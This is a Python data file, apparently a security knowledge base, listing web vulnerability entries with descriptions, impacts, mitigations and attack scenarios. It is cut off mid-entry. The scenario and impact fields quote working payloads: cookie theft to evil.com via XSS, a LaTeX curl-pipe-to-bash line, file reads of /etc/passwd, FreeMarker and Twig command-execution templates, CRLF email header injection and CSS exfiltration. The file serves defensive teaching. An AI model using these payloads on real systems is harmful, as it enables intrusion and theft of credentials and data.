WEB_EXTENDED2_VULNS = [

    # ── DNS Rebinding ─────────────────────────────────────────────────────────
    {
        "slug": "dns-rebinding",
        "title": "DNS Rebinding",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["web", "browser"],
        "description": (
            "DNS rebinding attacks exploit the browser's same-origin policy by initially resolving a "
            "domain to the attacker's server, then re-resolving it to a target's private IP address "
            "(e.g., 192.168.1.1 or 127.0.0.1). Once the DNS TTL expires, the attacker serves content "
            "that makes the browser believe it is communicating with the attacker's domain while actually "
            "sending requests to internal services. This bypasses SOP as the origin remains constant "
            "even though the IP changes."
        ),
        "impact": (
            "DNS rebinding allows a remote attacker to interact with services bound to localhost or "
            "internal network IPs through a victim's browser — including routers, IoT devices, "
            "Kubernetes dashboards, developer services (Jupyter, Redis, Elasticsearch), and cloud "
            "metadata endpoints. Credentials, tokens, and sensitive data can be exfiltrated."
        ),
        "mitigations": [
            "Validate the Host header on all internal services and reject unexpected values",
            "Bind sensitive services to 127.0.0.1 and require authentication even on localhost",
            "Use DNS rebinding protection in DNS resolvers (reject private IPs in public DNS responses)",
            "Implement browser-level protections using Private Network Access (Chrome) headers",
            "Avoid exposing internal dev services without authentication on developer workstations",
        ],
        "cwe_ids": ["CWE-346", "CWE-350"],
        "owasp_refs": ["A05:2021"],
        "cve_ids": [],
        "scenario": (
            "An attacker registers evil.com with a 1-second TTL. The victim visits evil.com, which loads "
            "malicious JS. After TTL expires, the attacker re-points evil.com to 192.168.1.1. The JS "
            "then makes fetch() requests that the browser sends to the router's admin panel, "
            "returning its configuration and admin credentials."
        ),
        "references": [
            "https://github.com/brannondorsey/whonow",
        ],
        "tags": ["dns", "rebinding", "browser", "same-origin", "internal-network"],
    },

    # ── WebSocket Attacks ─────────────────────────────────────────────────────
    {
        "slug": "websocket-message-injection",
        "title": "WebSocket Message Injection",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["web"],
        "description": (
            "WebSocket connections are long-lived bidirectional channels where messages may be processed "
            "server-side without the same level of input validation applied to HTTP requests. If a server "
            "processes WebSocket message content in downstream operations — SQL queries, command execution, "
            "template rendering, or LDAP queries — without sanitization, injection vulnerabilities arise. "
            "Additionally, WebSocket endpoints often lack CSRF protections since they don't send cookies "
            "via standard request mechanisms during the upgrade handshake."
        ),
        "impact": (
            "WebSocket injection vulnerabilities can lead to SQL injection, XSS reflected back to other "
            "connected clients in multi-user applications (chat, collaboration tools), command injection, "
            "or server-side template injection. The real-time nature means payloads are executed immediately "
            "and may affect all connected sessions simultaneously."
        ),
        "mitigations": [
            "Apply the same input validation and output encoding to WebSocket messages as HTTP endpoints",
            "Validate the Origin header during the WebSocket handshake to prevent unauthorized connections",
            "Authenticate WebSocket connections using tokens passed in the handshake or first message",
            "Implement per-message rate limiting and content-length restrictions",
            "Use parameterized queries and template engines with auto-escaping for all WS-triggered processing",
        ],
        "cwe_ids": ["CWE-20", "CWE-116"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "A real-time chat application reflects WebSocket messages to all users without encoding. "
            "An attacker sends {\"msg\": \"<script>document.location='https://evil.com?c='+document.cookie</script>\"} "
            "and all connected users' session cookies are exfiltrated to the attacker."
        ),
        "references": [
            "https://portswigger.net/web-security/websockets",
        ],
        "tags": ["websocket", "injection", "xss", "real-time", "web"],
    },

    # ── PostMessage Vulnerabilities ───────────────────────────────────────────
    {
        "slug": "postmessage-origin-not-verified",
        "title": "Insecure postMessage Origin Validation",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["web", "browser"],
        "description": (
            "The HTML5 postMessage API enables cross-origin communication between frames and windows. "
            "When a message receiver does not verify event.origin or uses a weak check (startsWith, "
            "includes, or regex bypass), an attacker-controlled origin can send arbitrary messages to "
            "the target window. Similarly, when postMessage senders use targetOrigin='*' for sensitive "
            "messages, any page that embeds the sender can intercept authentication tokens, PII, or "
            "other sensitive data passed through the message channel."
        ),
        "impact": (
            "Lack of origin validation allows cross-origin pages to inject commands into embedded iframes "
            "(triggering actions like logout, navigation, or data submission). Insecure targetOrigin='*' "
            "leaks sensitive tokens to any listening iframe, enabling account takeover in OAuth flows "
            "and single sign-on integrations that use postMessage for token delivery."
        ),
        "mitigations": [
            "Always validate event.origin against an allowlist of expected origins in message listeners",
            "Use strict equality checks (=== 'https://trusted.com') not includes/startsWith",
            "Always specify an explicit targetOrigin when sending sensitive messages (never use '*')",
            "Avoid passing authentication tokens via postMessage; prefer server-side session mechanisms",
            "Implement Content Security Policy frame-ancestors to restrict which origins can embed your page",
        ],
        "cwe_ids": ["CWE-346", "CWE-345"],
        "owasp_refs": ["A01:2021"],
        "cve_ids": [],
        "scenario": (
            "An OAuth callback page sends `window.parent.postMessage({token: accessToken}, '*')`. "
            "An attacker creates a malicious page, embeds the OAuth provider's callback URL in an iframe, "
            "and listens for the message event to steal the access token."
        ),
        "references": [
            "https://portswigger.net/web-security/dom-based/controlling-the-web-message-source",
        ],
        "tags": ["postmessage", "iframe", "browser", "origin", "csrf"],
    },

    # ── JWT RS256 to HS256 Confusion ──────────────────────────────────────────
    {
        "slug": "jwt-algorithm-confusion",
        "title": "JWT Algorithm Confusion (RS256 to HS256)",
        "category_slug": "web",
        "parent_slug": "jwt-vulnerabilities",
        "severity": "Critical",
        "platform_tags": ["web", "api"],
        "description": (
            "JWT algorithm confusion attacks exploit servers that accept multiple signing algorithms. "
            "If a server uses RS256 (asymmetric, public/private key), its public key is often published "
            "or discoverable. An attacker can forge a token by switching the algorithm to HS256 (symmetric) "
            "and signing it with the public key itself. Vulnerable JWT libraries that accept a client-supplied "
            "algorithm may then verify the signature using the public key as the HMAC secret — successfully "
            "validating the forged token."
        ),
        "impact": (
            "Algorithm confusion allows an attacker to sign arbitrary JWT payloads — including modified "
            "roles, user IDs, and permissions — that the server will accept as legitimate. The result is "
            "complete authentication bypass and privilege escalation to any user or role in the system, "
            "including administrative accounts."
        ),
        "mitigations": [
            "Enforce a fixed, server-side algorithm; never allow the algorithm to be specified by the client",
            "Use up-to-date JWT libraries that reject algorithm switching by default",
            "Use separate keys for different algorithms and validate key type matches the expected algorithm",
            "Reject tokens with alg:none or unexpected algorithms outright at the parsing stage",
            "Regularly test JWT implementations using jwt_tool or similar audit tools",
        ],
        "cwe_ids": ["CWE-327", "CWE-347"],
        "owasp_refs": ["A02:2021"],
        "cve_ids": ["CVE-2022-21449"],
        "scenario": (
            "An API server publishes its RS256 public key at /.well-known/jwks.json. An attacker "
            "downloads the public key, crafts a JWT with {alg: 'HS256', sub: 'admin'}, signs it "
            "using the public key as the HMAC secret, and the server validates it successfully, "
            "granting admin access."
        ),
        "references": [
            "https://portswigger.net/web-security/jwt/algorithm-confusion",
        ],
        "tags": ["jwt", "algorithm-confusion", "rs256", "hs256", "authentication-bypass"],
    },

    # ── OAuth Attacks ─────────────────────────────────────────────────────────
    {
        "slug": "oauth-state-parameter-missing",
        "title": "OAuth CSRF — Missing State Parameter",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "The OAuth 2.0 state parameter serves as a CSRF token, binding the authorization request "
            "to the user's session. When the state parameter is absent, predictable, or not validated "
            "on the callback, an attacker can craft an authorization code flow initiation and trick a "
            "victim into completing it. This allows the attacker to link their own OAuth provider account "
            "to the victim's application account (account hijacking) or force the victim to authorize "
            "an attacker-controlled OAuth application."
        ),
        "impact": (
            "A missing state parameter enables OAuth CSRF attacks that can link an attacker's social "
            "account to the victim's application profile, allowing the attacker to log in as the victim "
            "using their own credentials. In applications with financial or sensitive data, this "
            "constitutes a full account takeover without any credential phishing."
        ),
        "mitigations": [
            "Generate a cryptographically random state parameter for every OAuth authorization request",
            "Validate the returned state parameter against the session-stored value on the callback endpoint",
            "Use PKCE (Proof Key for Code Exchange) in addition to state for public clients",
            "Bind the state parameter to the user's session ID and invalidate it after single use",
            "Implement nonce validation for OpenID Connect flows",
        ],
        "cwe_ids": ["CWE-352", "CWE-287"],
        "owasp_refs": ["A01:2021", "A07:2021"],
        "cve_ids": [],
        "scenario": (
            "A social login feature initiates OAuth without a state parameter. An attacker starts an "
            "OAuth flow with their own Facebook account, captures the callback URL with the authorization "
            "code, and sends it to the victim via CSRF. The victim's session completes the flow, linking "
            "the attacker's Facebook account to the victim's application account."
        ),
        "references": [
            "https://portswigger.net/web-security/oauth",
        ],
        "tags": ["oauth", "csrf", "state-parameter", "authentication", "account-hijacking"],
    },
    {
        "slug": "oauth-open-redirect-token-leak",
        "title": "OAuth Token Leak via Open Redirect",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "OAuth 2.0 authorization servers issue tokens and codes to registered redirect_uri values. "
            "When an authorization server allows open redirects at or below a registered redirect URI, "
            "an attacker can craft an authorization URL with a redirect_uri pointing to a known open "
            "redirect on the legitimate domain. The authorization code or implicit flow access token "
            "is then forwarded via the Referer header or fragment to the attacker's site."
        ),
        "impact": (
            "Access tokens or authorization codes leaked via open redirect can be used to access the "
            "victim's account on the resource server. Implicit flow tokens are immediately usable; "
            "authorization codes can be exchanged for long-lived tokens if the client secret is known "
            "or if PKCE is not enforced."
        ),
        "mitigations": [
            "Enforce exact-match redirect_uri validation; never allow prefix or wildcard matching",
            "Audit all registered OAuth clients for redirect_uri values pointing to known-redirect endpoints",
            "Avoid open redirects anywhere on the authorization server's domain",
            "Use the code flow with PKCE instead of implicit flow to prevent token exposure in fragments",
            "Set short access token lifetimes and use refresh token rotation",
        ],
        "cwe_ids": ["CWE-601", "CWE-200"],
        "owasp_refs": ["A01:2021"],
        "cve_ids": [],
        "scenario": (
            "An OAuth app has redirect_uri registered as https://app.com/. The attacker finds an open "
            "redirect at https://app.com/redirect?url=https://evil.com. They send the victim an OAuth "
            "authorization URL with redirect_uri=https://app.com/redirect?url=https://evil.com. "
            "The victim is redirected with the token in the fragment, which the attacker captures via "
            "a script on evil.com."
        ),
        "references": [
            "https://portswigger.net/web-security/oauth/preventing",
        ],
        "tags": ["oauth", "open-redirect", "token-leak", "redirect-uri", "authentication"],
    },

    # ── Content Security Policy Bypass ────────────────────────────────────────
    {
        "slug": "csp-bypass",
        "title": "Content Security Policy Bypass",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["web", "browser"],
        "description": (
            "Content Security Policy (CSP) restricts which scripts, styles, and resources can be loaded "
            "by a web page, mitigating XSS. However, CSP is frequently misconfigured in ways that allow "
            "bypass: use of 'unsafe-inline' or 'unsafe-eval' negates script-src protections; overly broad "
            "allowlists including CDNs (*.cloudflare.com, ajax.googleapis.com) can be abused via JSONP "
            "callbacks or hosted gadgets; base-uri directives missing allow base tag injection; "
            "and object-src: * allows Flash/plugin-based XSS."
        ),
        "impact": (
            "A bypassed CSP provides no protection against XSS, allowing attacker-controlled scripts to "
            "execute. Specifically, JSONP endpoint abuse on allowlisted CDNs enables script execution "
            "under the site's origin, granting access to cookies, localStorage, and the ability to "
            "make authenticated requests."
        ),
        "mitigations": [
            "Avoid 'unsafe-inline' and 'unsafe-eval'; use nonces or hashes for inline scripts",
            "Do not allowlist CDN domains; serve scripts from your own domain or use SRI",
            "Set base-uri 'none' or 'self' to prevent base tag injection",
            "Set object-src 'none' and plugin-types '' to eliminate plugin vectors",
            "Use a CSP evaluator tool (csp-evaluator.withgoogle.com) to audit your policy",
        ],
        "cwe_ids": ["CWE-693", "CWE-116"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "A site's CSP includes script-src 'self' https://ajax.googleapis.com. The attacker injects "
            "<script src=\"https://ajax.googleapis.com/ajax/libs/angularjs/1.0.0/angular.min.js\"></script> "
            "and uses AngularJS template injection ({{constructor.constructor('alert(1)')()}}) to execute "
            "arbitrary JS, bypassing the CSP completely."
        ),
        "references": [
            "https://portswigger.net/research/bypassing-csp-with-policy-injection",
            "https://csp-evaluator.withgoogle.com/",
        ],
        "tags": ["csp", "bypass", "xss", "browser", "security-headers"],
    },

    # ── Service Worker Attacks ─────────────────────────────────────────────────
    {
        "slug": "malicious-service-worker",
        "title": "Malicious Service Worker Registration",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["web", "browser"],
        "description": (
            "Service Workers are JavaScript files registered by web pages that intercept network "
            "requests and can cache and serve responses independently of the page. If an attacker "
            "can inject or register a malicious service worker — via XSS, subdomain takeover, or "
            "a path-relative service worker scope — they gain persistent control over all HTTP "
            "traffic within the worker's scope for any user who visits the page. Service workers "
            "persist across browser restarts and survive page navigation."
        ),
        "impact": (
            "A malicious service worker acts as a persistent man-in-the-browser, intercepting all "
            "requests including form submissions, authentication tokens, and API calls. It can modify "
            "responses to inject payloads into every page, exfiltrate credentials, or serve phishing "
            "content from the legitimate origin — surviving even after the original XSS or injection "
            "is remediated."
        ),
        "mitigations": [
            "Set the Service-Worker-Allowed response header to restrict service worker scope",
            "Audit and monitor registered service workers via Chrome DevTools → Application → Service Workers",
            "Prevent XSS to eliminate the primary service worker injection vector",
            "Ensure service worker JS files are served with proper MIME types and cache-control headers",
            "Implement Subresource Integrity for service worker scripts",
        ],
        "cwe_ids": ["CWE-494", "CWE-116"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "An attacker exploits a stored XSS to register a service worker at /sw.js from their "
            "controlled CDN. The worker intercepts all fetch events and exfiltrates request bodies "
            "and response tokens to the attacker's server, persisting across browser sessions for "
            "every subsequent visitor."
        ),
        "references": [
            "https://portswigger.net/research/hijacking-service-workers-via-dom-clobbering",
        ],
        "tags": ["service-worker", "xss", "persistence", "browser", "web"],
    },

    # ── Zip Slip ──────────────────────────────────────────────────────────────
    {
        "slug": "zip-slip",
        "title": "Zip Slip Path Traversal via Archive Upload",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "Zip Slip is a path traversal vulnerability in archive extraction routines. Maliciously "
            "crafted ZIP, TAR, JAR, WAR, or similar archives can contain file entries with relative "
            "path sequences (../../) that cause extraction to write files outside the intended directory. "
            "When applications allow users to upload archives and extract them server-side without "
            "validating the extracted path of each entry, an attacker can overwrite arbitrary files "
            "on the filesystem."
        ),
        "impact": (
            "Zip Slip can be used to overwrite web application configuration files, server-side scripts, "
            "SSH authorized_keys, cron jobs, or any other file writable by the web server process. "
            "Overwriting an executable or cron script typically achieves remote code execution. "
            "The vulnerability affects Java, Python, Ruby, Go, and many other language ecosystems."
        ),
        "mitigations": [
            "Validate each archive entry path: canonicalize and ensure it starts within the intended extraction directory",
            "Reject or skip archive entries with absolute paths or directory traversal sequences",
            "Use up-to-date archive extraction libraries that include Zip Slip protections",
            "Run extraction processes under a low-privilege account with write access only to the extraction directory",
            "Scan extracted file paths before writing: `if (!path.startsWith(destDir)) throw new IOException()`",
        ],
        "cwe_ids": ["CWE-22"],
        "owasp_refs": ["A01:2021", "A03:2021"],
        "cve_ids": ["CVE-2018-1002201"],
        "scenario": (
            "A deployment platform allows users to upload ZIP files for extraction. An attacker crafts "
            "a ZIP with an entry named ../../etc/cron.d/backdoor containing a cron job. "
            "The extraction writes the cron entry outside the sandbox, which executes a reverse shell "
            "at the next cron interval."
        ),
        "references": [
            "https://snyk.io/research/zip-slip-vulnerability",
        ],
        "tags": ["path-traversal", "zip-slip", "file-upload", "rce", "archive"],
    },

    # ── CSS Injection ─────────────────────────────────────────────────────────
    {
        "slug": "css-injection",
        "title": "CSS Injection",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["web", "browser"],
        "description": (
            "CSS injection occurs when attacker-controlled content is injected into a CSS context — "
            "a style attribute, a style block, or an external stylesheet URL — without proper escaping. "
            "While CSS does not execute JavaScript directly (in modern browsers), it can be used to "
            "exfiltrate data by exploiting CSS attribute selectors and background-image URL requests. "
            "An attacker can leak CSRF tokens, secret values in input fields, or other data rendered "
            "in the DOM by crafting selectors like `input[value^='a'] { background: url(evil.com?a) }`."
        ),
        "impact": (
            "CSS injection enables data exfiltration from the page, including CSRF tokens, hidden field "
            "values, and text content visible in the DOM. In legacy browsers or environments with "
            "unsafe-inline CSP allowed, CSS can also be used to mount UI redressing (clickjacking) "
            "attacks by overlaying content. In some configurations, CSS expressions or `moz-binding` "
            "have historically enabled JavaScript execution."
        ),
        "mitigations": [
            "Escape CSS-special characters when inserting user data into any CSS context",
            "Prohibit user-controlled style attribute values; use allowlisted CSS classes instead",
            "Set a strict CSP that restricts style-src to 'self' and eliminates 'unsafe-inline'",
            "Validate and sanitize user input on the server side before rendering in CSS contexts",
            "Avoid rendering secret values (CSRF tokens) as visible DOM text that CSS selectors can target",
        ],
        "cwe_ids": ["CWE-74", "CWE-116"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "A web app allows users to customize their profile page color via a style parameter. "
            "An attacker injects: background:url(https://evil.com/?leak= and a CSS attribute selector "
            "that exfiltrates the CSRF token from a hidden input field character by character "
            "using recursive CSS injection and background-image beacon requests."
        ),
        "references": [
            "https://portswigger.net/research/blind-css-exfiltration",
        ],
        "tags": ["css", "injection", "data-exfiltration", "csrf", "browser"],
    },

    # ── LaTeX Injection ───────────────────────────────────────────────────────
    {
        "slug": "latex-injection",
        "title": "LaTeX Injection",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "LaTeX injection occurs when user-supplied input is passed to a LaTeX engine (pdflatex, "
            "xelatex, lualatex) without sanitization to generate PDF or other document output. "
            "LaTeX provides powerful commands for reading files (\\input{}, \\include{}, \\verbatiminput{}), "
            "executing system commands (\\write18{}, \\immediate\\write18{}), and making network "
            "connections. Applications that render user-provided content via LaTeX — such as math "
            "formula renderers, resume builders, and academic paper generators — are commonly vulnerable."
        ),
        "impact": (
            "LaTeX command injection can achieve arbitrary file read (\\input{/etc/passwd}), server-side "
            "request forgery, and in environments where shell escape is enabled, full remote code "
            "execution (\\write18{curl evil.com | bash}). Sensitive configuration files, private keys, "
            "and application source code can be exfiltrated into the rendered PDF output."
        ),
        "mitigations": [
            "Disable LaTeX shell escape (--no-shell-escape flag) unconditionally in rendering pipelines",
            "Run LaTeX compilation in a sandboxed container with no network access and read-only filesystem",
            "Validate and allowlist LaTeX input; reject or strip commands that access files or execute code",
            "Use a LaTeX sanitization library appropriate for the use case (e.g., math-only rendering)",
            "Avoid passing user input directly to LaTeX if possible; use alternative rendering engines",
        ],
        "cwe_ids": ["CWE-78", "CWE-94"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "A scientific paper platform allows users to enter LaTeX for math rendering. An attacker "
            "submits \\input{/etc/passwd} which is compiled server-side with shell escape enabled. "
            "The rendered PDF includes the contents of /etc/passwd as part of the document output."
        ),
        "references": [
            "https://0day.work/hacking-with-latex/",
        ],
        "tags": ["latex", "injection", "file-read", "rce", "pdf"],
    },

    # ── SMTP Header Injection ─────────────────────────────────────────────────
    {
        "slug": "smtp-header-injection",
        "title": "SMTP Header Injection",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["web"],
        "description": (
            "SMTP header injection occurs when user-controlled input is embedded in email headers "
            "(From, To, Subject, Cc, Bcc, Reply-To) without sanitization. SMTP headers are separated "
            "by CRLF (\\r\\n), so injecting these sequences allows an attacker to add arbitrary headers, "
            "modify recipients, include additional message bodies, or insert CC/BCC fields to redirect "
            "copies of the email to unintended recipients. Contact forms, password reset mailers, and "
            "notification systems are common targets."
        ),
        "impact": (
            "SMTP header injection can be used to send spam or phishing emails through the victim's "
            "mail server using the application's trusted email identity, bypassing spam filters. "
            "Attackers may redirect password reset emails to themselves, add BCC recipients to "
            "internal notifications, or use the application as an open mail relay for bulk spam campaigns."
        ),
        "mitigations": [
            "Strip or reject CRLF sequences (\\r and \\n) from all user inputs used in email headers",
            "Use a well-maintained email library that handles header encoding and CRLF injection prevention",
            "Validate email addresses using strict RFC 5322 compliant parsing",
            "Avoid using raw user input directly in To, CC, BCC, From, or Subject headers",
            "Implement SPF, DKIM, and DMARC to limit the impact of email spoofing",
        ],
        "cwe_ids": ["CWE-93", "CWE-20"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "A contact form uses the user-supplied email as the From header. An attacker submits "
            "email=attacker@evil.com%0D%0ABcc:victim@company.com, causing all contact form submissions "
            "to be BCC'd to the victim's inbox, eventually triggering a company-wide spam campaign "
            "originating from the web application's mail server."
        ),
        "references": [
            "https://owasp.org/www-community/attacks/SMTP_Injection",
        ],
        "tags": ["smtp", "email", "header-injection", "spam", "crlf"],
    },

    # ── HTTP Request Tunneling ─────────────────────────────────────────────────
    {
        "slug": "http-request-tunneling",
        "title": "HTTP Request Tunneling",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "HTTP request tunneling (also known as HTTP/2 request smuggling) exploits discrepancies "
            "between how HTTP/2 front-end proxies and HTTP/1.1 back-end servers interpret request "
            "boundaries. An attacker can smuggle a complete HTTP/1.1 request hidden inside an HTTP/2 "
            "request body by exploiting H2.CL, H2.TE, or header injection into HTTP/1.1 downgrades. "
            "This allows poison of the back-end connection pool to affect other users' requests."
        ),
        "impact": (
            "HTTP request tunneling can be used to bypass front-end security controls (WAF, auth middleware), "
            "capture other users' request data (including authorization tokens and cookies), perform "
            "SSRF to internal services only accessible to the back-end, and poison web cache entries "
            "to serve attacker-controlled responses to other users."
        ),
        "mitigations": [
            "Disable HTTP/1.1 keep-alive on back-end server connections; use HTTP/2 end-to-end",
            "Configure front-end proxies to normalize ambiguous Transfer-Encoding and Content-Length headers",
            "Use a WAF that understands HTTP desync vulnerabilities and blocks smuggled requests",
            "Audit proxy configurations for H2 to H1 downgrade behavior",
            "Test with PortSwigger's HTTP Request Smuggler Burp extension",
        ],
        "cwe_ids": ["CWE-444"],
        "owasp_refs": ["A05:2021"],
        "cve_ids": ["CVE-2022-31813"],
        "scenario": (
            "An attacker sends an HTTP/2 POST request to a load balancer that downgrades to HTTP/1.1. "
            "The request body contains a smuggled GET request to /admin/delete-user. The back-end "
            "processes both requests — the legitimate POST and the smuggled admin request — "
            "executing the admin action under the attacker's IP but bypassing the front-end auth check."
        ),
        "references": [
            "https://portswigger.net/research/http2",
        ],
        "tags": ["http2", "request-smuggling", "tunneling", "proxy", "desync"],
    },

    # ── Log Injection ─────────────────────────────────────────────────────────
    {
        "slug": "log-injection",
        "title": "Log Injection",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["web"],
        "description": (
            "Log injection occurs when user-supplied data is written to application, access, or security "
            "logs without sanitization. An attacker can inject fake log entries by embedding newline "
            "characters, log format delimiters, or structured log fields into input values. In SIEM "
            "systems and log management platforms, injected entries may masquerade as legitimate events, "
            "creating false audit trails or triggering automated responses. Log4Shell (CVE-2021-44228) "
            "demonstrated that log data can also trigger remote code execution via JNDI lookups."
        ),
        "impact": (
            "Log injection enables attackers to forge audit trails, obscure evidence of malicious activity, "
            "cause log analysis tools to misparse entries, or trigger downstream vulnerabilities in log "
            "processing pipelines. In severe cases (Log4Shell), logging unsanitized user input resulted "
            "in widespread remote code execution via JNDI string interpolation in log messages."
        ),
        "mitigations": [
            "Sanitize log data: remove or encode CRLF, tab characters, and log format delimiters",
            "Use structured logging (JSON) with typed fields rather than string concatenation",
            "Disable JNDI lookups in Log4j 2 (log4j2.formatMsgNoLookups=true or upgrade to 2.17+)",
            "Treat log data as untrusted; avoid executing or deserializing content from logs",
            "Restrict write access to log files and alert on unusual log volume or format anomalies",
        ],
        "cwe_ids": ["CWE-117", "CWE-116"],
        "owasp_refs": ["A09:2021", "A03:2021"],
        "cve_ids": ["CVE-2021-44228"],
        "scenario": (
            "A username login field is logged on failure as: `Failed login for user: <username>`. "
            "An attacker submits username=`admin\\n2023-01-01 INFO Login successful for user: admin` "
            "injecting a fake success entry into the audit log, obscuring a brute-force attack in "
            "the log analysis dashboard."
        ),
        "references": [
            "https://owasp.org/www-community/attacks/Log_Injection",
            "https://nvd.nist.gov/vuln/detail/CVE-2021-44228",
        ],
        "tags": ["log-injection", "log4shell", "audit", "crlf", "jndi"],
    },

    # ── Server-Side Template Injection — Freemarker ───────────────────────────
    {
        "slug": "ssti-freemarker",
        "title": "SSTI — FreeMarker Template Injection",
        "category_slug": "web",
        "parent_slug": "ssti",
        "severity": "Critical",
        "platform_tags": ["web", "java"],
        "description": (
            "FreeMarker is a Java-based server-side template engine widely used in enterprise "
            "applications. When user input is rendered as part of a FreeMarker template, attackers "
            "can inject FreeMarker directives to access Java class objects. Specifically, the "
            "`freemarker.template.utility.Execute` class and `freemarker.template.utility.ObjectConstructor` "
            "can be instantiated via template expressions to execute arbitrary system commands on the "
            "underlying server."
        ),
        "impact": (
            "FreeMarker SSTI provides full remote code execution on the server under the JVM process "
            "identity. Attackers can read configuration files, extract credentials, spawn reverse shells, "
            "and enumerate the internal network. The impact is equivalent to OS command injection at "
            "the application server level."
        ),
        "mitigations": [
            "Never render user-controlled content as a FreeMarker template; treat all user input as data",
            "Use FreeMarker's Configuration.setNewBuiltinClassResolver(TemplateClassResolver.SAFER_RESOLVER) to restrict class access",
            "Upgrade to FreeMarker 2.3.30+ which restricts dangerous built-ins by default",
            "Implement input validation to reject template directives (${, <#, [#) from user input",
            "Run the application with least-privilege OS user permissions to limit RCE impact",
        ],
        "cwe_ids": ["CWE-94", "CWE-1336"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": ["CVE-2021-25770"],
        "scenario": (
            "An enterprise HR portal renders the logged-in user's display name as: Welcome ${username}! "
            "An attacker changes their display name to `${\"freemarker.template.utility.Execute\"?new()(\"id\")}` "
            "and upon page load, the server executes the `id` command and returns its output in the response."
        ),
        "references": [
            "https://portswigger.net/research/server-side-template-injection",
        ],
        "tags": ["ssti", "freemarker", "java", "rce", "template-injection"],
    },

    # ── SSTI Twig ─────────────────────────────────────────────────────────────
    {
        "slug": "ssti-twig",
        "title": "SSTI — Twig Template Injection",
        "category_slug": "web",
        "parent_slug": "ssti",
        "severity": "Critical",
        "platform_tags": ["web", "php"],
        "description": (
            "Twig is a PHP templating engine used by Symfony, Drupal, and many PHP frameworks. "
            "Server-side template injection in Twig allows an attacker who can control template "
            "content to execute arbitrary PHP code. Twig 1.x is particularly vulnerable via "
            "`{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}`. "
            "Twig 2/3 requires bypassing sandbox mode, but misconfigurations or custom extensions "
            "can still expose RCE paths."
        ),
        "impact": (
            "Twig SSTI in unsandboxed environments yields arbitrary PHP code execution, enabling "
            "reading of application source code, database credentials, and environment variables, "
            "as well as spawning reverse shells. Even sandbox-escaped Twig code can access PHP "
            "functions that perform file reads or network calls."
        ),
        "mitigations": [
            "Never pass user-controlled input as a Twig template string; always use variable substitution",
            "Enable and configure Twig's sandbox mode for any user-influenced template rendering",
            "Upgrade to Twig 3.x and audit custom extensions for dangerous function exposure",
            "Validate that template content is sourced only from trusted, developer-controlled files",
            "Apply WAF rules to detect and block template injection payloads ({{, {%, {#)",
        ],
        "cwe_ids": ["CWE-94", "CWE-1336"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": ["CVE-2022-23614"],
        "scenario": (
            "A PHP e-commerce platform uses Twig to render custom email templates specified by "
            "store owners. A malicious store owner sets the email template to "
            "`{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('cat /etc/passwd')}}` "
            "and previews it, receiving the server's /etc/passwd content in the preview response."
        ),
        "references": [
            "https://portswigger.net/research/server-side-template-injection",
        ],
        "tags": ["ssti", "twig", "php", "rce", "template-injection"],
    },

    # ── GraphQL Query Depth Attack ─────────────────────────────────────────────
    {
        "slug": "graphql-depth-attack",
        "title": "GraphQL Deep Query Denial of Service",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["web", "api"],
        "description": (
            "GraphQL's recursive query syntax allows deeply nested queries that can cause exponential "
            "CPU and memory consumption on the server. Circular schema relationships (User → Friends → User) "
            "can be exploited by nesting queries hundreds of levels deep. Combined with field aliasing, "
            "a single malicious query can generate millions of resolver calls, effectively crashing "
            "the GraphQL server with a single HTTP request. This requires no authentication in many "
            "public APIs."
        ),
        "impact": (
            "Deep query attacks can completely exhaust server CPU, memory, and database connection pools "
            "with a single request. In serverless or auto-scaling environments, they can generate "
            "significant cost. In monolithic deployments, they cause complete service unavailability "
            "for all users."
        ),
        "mitigations": [
            "Implement query depth limiting (maximum depth of 5-10 levels is typical)",
            "Implement query complexity analysis to reject queries above a cost threshold",
            "Use query timeout settings at the GraphQL layer and database layer",
            "Disable field-level circular relationships in the schema where possible",
            "Rate-limit GraphQL queries per IP and per authenticated user",
        ],
        "cwe_ids": ["CWE-770", "CWE-400"],
        "owasp_refs": ["API4:2023"],
        "cve_ids": [],
        "scenario": (
            "A GraphQL API exposes a User type with a friends field that returns [User]. "
            "An attacker sends a query nested 100 levels deep: `{ user { friends { friends { friends { ... } } } } }`. "
            "The server attempts 2^100 database lookups, exhausting memory within seconds."
        ),
        "references": [
            "https://owasp.org/www-project-api-security/",
        ],
        "tags": ["graphql", "dos", "deep-query", "complexity", "api"],
    },

    # ── Parameter Pollution ───────────────────────────────────────────────────
    {
        "slug": "http-parameter-pollution-server",
        "title": "HTTP Parameter Pollution — Server Side",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["web"],
        "description": (
            "HTTP Parameter Pollution (HPP) occurs when an attacker submits multiple parameters with "
